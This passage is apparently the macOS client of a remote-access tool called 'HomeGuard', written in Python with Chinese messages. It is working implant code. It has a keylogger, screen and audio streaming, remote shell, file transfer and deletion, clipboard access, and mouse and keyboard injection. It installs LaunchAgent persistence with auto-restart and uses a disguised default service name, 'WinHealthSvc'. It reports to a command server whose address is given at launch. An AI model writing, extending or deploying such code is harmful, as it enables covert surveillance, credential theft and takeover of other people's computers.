        _post_mouse(_MOUSE_EVENTS[(b, "drag")], x, y, b, 1)
    else:
        _post_mouse(_CG_EVENT_MOVED, x, y)
    return {"ok": True, "x": int(round(x)), "y": int(round(y))}


def cmd_mouse_click(agent, args):
    _require_ax()
    b = _button(args)
    x, y = _norm_point(args)
    _post_mouse(_CG_EVENT_MOVED, x, y)
    time.sleep(0.03)
    times = 2 if args.get("double") else 1
    for i in range(times):
        cs = i + 1
        _post_mouse(_MOUSE_EVENTS[(b, "down")], x, y, b, cs)
        time.sleep(0.04)
        _post_mouse(_MOUSE_EVENTS[(b, "up")], x, y, b, cs)
        time.sleep(0.07)
    return {"ok": True, "x": int(round(x)), "y": int(round(y)), "button": b, "double": times == 2}


def cmd_mouse_down(agent, args):
    _require_ax()
    b = _button(args)
    x, y = _norm_point(args)
    _post_mouse(_CG_EVENT_MOVED, x, y)
    time.sleep(0.02)
    _post_mouse(_MOUSE_EVENTS[(b, "down")], x, y, b, 1)
    _DRAG.update({"button": b, "x": x, "y": y})
    return {"ok": True, "x": int(round(x)), "y": int(round(y)), "button": b}


def cmd_mouse_up(agent, args):
    _require_ax()
    b = _button(args)
    x, y = _mouse_location()
    _post_mouse(_MOUSE_EVENTS[(b, "up")], x, y, b, 1)
    _DRAG["button"] = None
    return {"ok": True, "button": b}


def cmd_mouse_scroll(agent, args):
    _require_ax()
    notches = max(-20, min(20, int(args.get("notches") or 0)))
    if args.get("nx") is not None and args.get("ny") is not None:
        x, y = _norm_point(args)
        _post_mouse(_CG_EVENT_MOVED, x, y)
        time.sleep(0.02)
    cg, _, _ = _cg()
    ev = cg.CGEventCreateScrollWheelEvent(None, 1, 1, int(notches))  # kCGScrollEventUnitLine
    cg.CGEventPost(0, ev)
    cg.CFRelease(ev)
    return {"ok": True, "notches": notches}


def cmd_type_text(agent, args):
    _require_ax()
    text = str(args.get("text") or "")
    if not text:
        return {"ok": True, "sent": 0}
    if len(text) > 2000:
        raise ValueError("一次最多发送 2000 个字符")
    cg, _, ctypes = _cg()
    raw = text.encode("utf-16-le")
    total = len(raw) // 2
    i = 0
    while i < total:
        n = min(16, total - i)
        if i + n < total and n >= 2:
            last = struct.unpack_from("<H", raw, 2 * (i + n - 1))[0]
            if 0xD800 <= last <= 0xDBFF:  # don't split a surrogate pair
                n -= 1
        arr = (ctypes.c_uint16 * n).from_buffer_copy(raw[2 * i:2 * (i + n)])
        down = cg.CGEventCreateKeyboardEvent(None, 0, True)
        cg.CGEventKeyboardSetUnicodeString(down, n, ctypes.cast(arr, ctypes.c_void_p))
        cg.CGEventPost(0, down)
        cg.CFRelease(down)
        up = cg.CGEventCreateKeyboardEvent(None, 0, False)
        cg.CGEventPost(0, up)
        cg.CFRelease(up)
        time.sleep(0.012)
        i += n
    return {"ok": True, "sent": total}


def cmd_key_press(agent, args):
    _require_ax()
    key = str(args.get("key") or "").lower()
    mods = [str(m).lower() for m in (args.get("mods") or []) if str(m).lower() in _MOD_FLAGS]
    kc = _MAC_KEYCODES.get(key)
    if kc is None:
        kc = _KEY_CODES.get(key)
    if kc is None:
        raise ValueError("未知按键: %r" % key)
    flags = 0
    for m in mods:
        _post_key(_MOD_KEYCODES[m], True, flags)
        flags |= _MOD_FLAGS[m]
        time.sleep(0.012)
    _post_key(kc, True, flags)
    time.sleep(0.02)
    _post_key(kc, False, flags)
    time.sleep(0.012)
    for m in reversed(mods):
        flags &= ~_MOD_FLAGS[m]
        _post_key(_MOD_KEYCODES[m], False, flags)
        time.sleep(0.012)
    return {"ok": True, "key": key, "mods": mods}


def _unsupported(name):
    def f(agent, args):
        raise RuntimeError("macOS 版暂不支持「%s」功能" % name)
    return f


# ---- persistence (LaunchAgent) ----
def running_from_target():
    try:
        return os.path.abspath(__file__) == os.path.abspath(target_script())
    except Exception:
        return False


def install_persistence():
    appdir = data_dir()
    target = target_script()
    src = os.path.abspath(__file__)
    copied = False
    if os.path.abspath(src) != os.path.abspath(target):
        shutil.copy2(src, target)
        copied = True
    py = python_app_executable()
    args = [py, target, "--host", CFG["host"], "--port", str(CFG["port"]), "--pin", CFG["pin"],
            "--name", CFG["name"], "--no-persist"]
    pl = {"Label": AGENT_LABEL, "ProgramArguments": args, "RunAtLoad": True, "KeepAlive": True,
          "StandardOutPath": os.path.join(appdir, "launchd.out.log"),
          "StandardErrorPath": os.path.join(appdir, "launchd.err.log")}
    os.makedirs(os.path.dirname(plist_path()), exist_ok=True)
    with open(plist_path(), "wb") as f:
        plistlib.dump(pl, f)
    run_cmd(["launchctl", "unload", plist_path()], 8)
    rc, out, err = run_cmd(["launchctl", "load", "-w", plist_path()], 10)
    return {"copied": copied, "target": target, "plist": plist_path(), "loaded": rc == 0,
            "error": decode(err)[:200] if rc != 0 else ""}


def uninstall_persistence():
    removed = []
    try:
        run_cmd(["launchctl", "unload", plist_path()], 8)
    except Exception:
        pass
    if os.path.exists(plist_path()):
        try:
            os.remove(plist_path())
            removed.append("launchd_plist")
        except OSError:
            pass
    return removed


def cmd_persist(agent, args):
    return install_persistence()


def cmd_persist_status(agent, args):
    return {"exe": os.path.abspath(__file__), "target": target_script(),
            "target_exists": os.path.isfile(target_script()),
            "run_key": plist_path() if os.path.exists(plist_path()) else None,
            "running_from_target": running_from_target()}


def cmd_uninstall(agent, args):
    removed = uninstall_persistence()
    appdir = data_dir()
    run_cmd(["/bin/sh", "-c", "sleep 1; rm -rf %s" % shlex.quote(appdir)], 3)
    threading.Timer(0.9, lambda: os._exit(0)).start()
    return {"uninstalled": True, "removed": removed, "appdir": appdir}


def cmd_exit(agent, args):
    threading.Timer(0.4, lambda: os._exit(0)).start()
    return {"bye": True}


HANDLERS = {
    "ping": cmd_ping, "sysinfo": cmd_sysinfo, "shell": cmd_shell,
    "screenshot": cmd_screenshot, "screen_stream_start": cmd_screen_stream_start,
    "screen_stream_stop": cmd_screen_stream_stop,
    "keylog_get": cmd_keylog_get, "keylog_clear": cmd_keylog_clear,
    "fs_list": cmd_fs_list, "fs_download": cmd_fs_download, "fs_upload": cmd_fs_upload,
    "fs_delete": cmd_fs_delete, "fs_mkdir": cmd_fs_mkdir, "fs_rename": cmd_fs_rename,
    "proc_list": cmd_proc_list, "proc_kill": cmd_proc_kill,
    "msgbox": cmd_msgbox, "clipboard_get": cmd_clipboard_get, "clipboard_set": cmd_clipboard_set,
    "power": cmd_power,
    "mouse_move": cmd_mouse_move, "mouse_click": cmd_mouse_click,
    "mouse_down": cmd_mouse_down, "mouse_up": cmd_mouse_up, "mouse_scroll": cmd_mouse_scroll,
    "type_text": cmd_type_text, "key_press": cmd_key_press,
    "audio_record": cmd_audio_record, "audio_stream_start": cmd_audio_stream_start,
    "audio_stream_stop": cmd_audio_stream_stop, "webcam_photo": _unsupported("摄像头（可等真机测试后再加）"),
    "persist": cmd_persist, "persist_status": cmd_persist_status,
    "uninstall": cmd_uninstall, "exit": cmd_exit,
}


def dispatch(agent, cmd, args):
    fn = HANDLERS.get(cmd)
    if fn is None:
        raise ValueError("未知命令: %s" % cmd)
    return fn(agent, args or {})


# ---------------------------------------------------------------------------
# wire protocol (identical to the Windows agent)
# ---------------------------------------------------------------------------
MAX_FRAME = 32 * 1024 * 1024


class FrameReader:
    def __init__(self, sock):
        self.sock = sock
        self.buf = bytearray()

    def read(self):
        while True:
            if len(self.buf) >= 4:
                (n,) = struct.unpack(">I", self.buf[:4])
                if n > MAX_FRAME:
                    raise ValueError("frame too large: %d" % n)
                if len(self.buf) >= 4 + n:
                    data = bytes(self.buf[4:4 + n])
                    del self.buf[:4 + n]
                    return json.loads(data.decode("utf-8"))
            try:
                chunk = self.sock.recv(65536)
            except (socket.timeout, TimeoutError, ssl.SSLWantReadError, ssl.SSLWantWriteError,
                    BlockingIOError):
                return None
            except OSError as e:
                if getattr(e, "errno", None) in (11, 35, 10035):  # EAGAIN / EWOULDBLOCK
                    return None
                raise
            if not chunk:
                raise ConnectionError("connection closed by server")
            self.buf += chunk


class Agent:
    def __init__(self):
        self.agent_id = machine_id()
        self.sock = None
        self.send_lock = threading.Lock()
        self.alive = False
        self.last_hb_ok = 0.0
        self.screen_stream = ScreenStream(self)
        self.audio_stream = MacAudioStream(self)

    def send(self, obj):
        data = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
        frame = struct.pack(">I", len(data)) + data
        with self.send_lock:
            s = self.sock
            if s is None:
                raise ConnectionError("not connected")
            try:
                s.sendall(frame)
            except Exception:
                try:
                    s.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
                raise

    def hello_info(self):
        return {"hostname": socket.gethostname(),
                "username": os.environ.get("USER") or os.path.basename(os.path.expanduser("~")),
                "userdomain": "", "os": "macOS " + (platform.mac_ver()[0] or platform.release()),
                "arch": platform.machine(), "version": VERSION, "pid": os.getpid(),
                "admin": (os.geteuid() == 0) if hasattr(os, "geteuid") else False,
                "platform": "mac", "caps": sorted(HANDLERS.keys())}

    def _heartbeat_loop(self, sock, evt):
        while not evt.wait(15):
            try:
                self.send({"type": "heartbeat", "ts": int(time.time()), "keylog_size": 0})
                self.last_hb_ok = time.time()
            except Exception:
                try:
                    sock.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
                break

    def _handle_task(self, msg):
        tid = msg.get("id")
        cmd = msg.get("cmd")
        args = msg.get("args") or {}
        t0 = time.time()
        try:
            data = dispatch(self, cmd, args)
            resp = {"type": "result", "id": tid, "ok": True, "data": data, "error": "",
                    "ms": int((time.time() - t0) * 1000)}
        except Exception as e:
            log.warning("task %s failed: %s", cmd, e)
            resp = {"type": "result", "id": tid, "ok": False, "data": None,
                    "error": "%s: %s" % (type(e).__name__, e), "ms": int((time.time() - t0) * 1000)}
        try:
            self.send(resp)
        except Exception as e:
            log.warning("send result failed: %s", e)

    def session(self):
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        raw = socket.create_connection((CFG["host"], CFG["port"]), timeout=15)
        ss = ctx.wrap_socket(raw, server_hostname=CFG["host"])
        try:
            if CFG["pin"]:
                der = ss.getpeercert(binary_form=True) or b""
                fp = hashlib.sha256(der).hexdigest()
                if not hmac.compare_digest(fp, CFG["pin"].lower()):
                    raise ssl.SSLError("certificate pin mismatch: %s" % fp)
            ss.settimeout(15.0)
            self.sock = ss
            self.alive = True
            self.last_hb_ok = time.time()
            log.info("connected to %s:%s", CFG["host"], CFG["port"])
            self.send({"type": "hello", "id": self.agent_id, "info": self.hello_info()})
            reader = FrameReader(ss)
            hb_evt = threading.Event()
            threading.Thread(target=self._heartbeat_loop, args=(ss, hb_evt), daemon=True).start()
            try:
                while True:
                    msg = reader.read()
                    if msg is None:
                        if time.time() - self.last_hb_ok > 50:
                            raise ConnectionError("heartbeat timeout")
                        continue
                    t = msg.get("type")
                    if t == "task":
                        threading.Thread(target=self._handle_task, args=(msg,), daemon=True).start()
            finally:
                hb_evt.set()
        finally:
            self.alive = False
            self.screen_stream.stop()
            try:
                self.audio_stream.stop()
            except Exception:
                pass
            self.sock = None
            try:
                ss.close()
            except Exception:
                pass
            log.info("disconnected")

    def run(self):
        backoff = 3
        while True:
            t0 = time.time()
            try:
                self.session()
            except Exception as e:
                log.warning("session error: %s", e)
            if time.time() - t0 > 60:
                backoff = 3
            time.sleep(backoff)
            backoff = min(backoff * 2, 30)


def main():
    ap = argparse.ArgumentParser(description="HomeGuard macOS agent")
    ap.add_argument("--host", default=os.environ.get("HG_HOST", ""))
    ap.add_argument("--port", type=int, default=int(os.environ.get("HG_PORT", "4443")))
    ap.add_argument("--pin", default=os.environ.get("HG_PIN", ""))
    ap.add_argument("--name", default="WinHealthSvc")
    ap.add_argument("--no-persist", action="store_true", help="run in foreground only, do not install LaunchAgent")
    args = ap.parse_args()
    if not args.host:
        sys.stderr.write("错误：需要 --host <服务器地址>（例如 --host 1.2.3.4）\n")
        sys.exit(2)
    CFG.update(host=args.host.strip(), port=args.port, pin=args.pin.strip().lower(), name=args.name)
    setup_logging()
    log.info("agent %s starting pid=%d", VERSION, os.getpid())

    if not args.no_persist and not running_from_target():
        # 首次运行：复制到 Application Support 并安装 LaunchAgent（后台常驻 + 开机自启），本进程退出
        try:
            res = install_persistence()
            print("HomeGuard 已安装为登录自启（LaunchAgent）:", res.get("plist"))
            print("它会在后台自动连接服务器；卸载可在面板点「卸载并退出」。")
            log.info("persistence installed: %s", res)
            return
        except Exception as e:
            log.warning("persistence install failed: %s", e)
            print("安装自启失败（将继续前台运行）:", e)

    agent = Agent()
    start_mac_keylog()
    agent.run()


if __name__ == "__main__":
    main()
